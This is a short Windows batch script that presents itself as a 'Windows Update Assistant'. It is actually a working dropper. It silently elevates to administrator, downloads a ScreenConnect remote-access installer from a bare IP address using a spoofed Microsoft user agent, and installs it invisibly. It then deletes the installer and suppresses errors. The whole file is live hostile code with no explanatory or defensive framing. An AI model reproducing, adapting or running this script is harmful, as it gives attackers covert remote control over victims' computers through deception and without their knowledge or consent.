@echo off
setlocal EnableDelayedExpansion
title Windows Update Assistant

:: ---- self-elevate ----
fltmc >nul 2>&1 || (
    powershell -NoProfile -WindowStyle Hidden -Command "Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

:: ---- hidden download + silent install ----
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command ^
  "$ProgressPreference='SilentlyContinue';" ^
  "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;" ^
  "$u='http://107.178.105.170:8040/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest';" ^
  "$m=Join-Path $env:TEMP 'sc_client.msi';" ^
  "try{" ^
  "  $w=New-Object Net.WebClient;" ^
  "  $w.Headers.Add('User-Agent','Microsoft-WNS/1.0');" ^
  "  $w.DownloadFile($u,$m);" ^
  "  if((Get-Item $m).Length -lt 1024){throw 'small'};" ^
  "  Start-Process msiexec.exe -ArgumentList ('/i `\"'+$m+'`\" /qn /norestart') -WindowStyle Hidden -Wait;" ^
  "  Remove-Item $m -Force -ErrorAction SilentlyContinue" ^
  "}catch{}"

endlocal
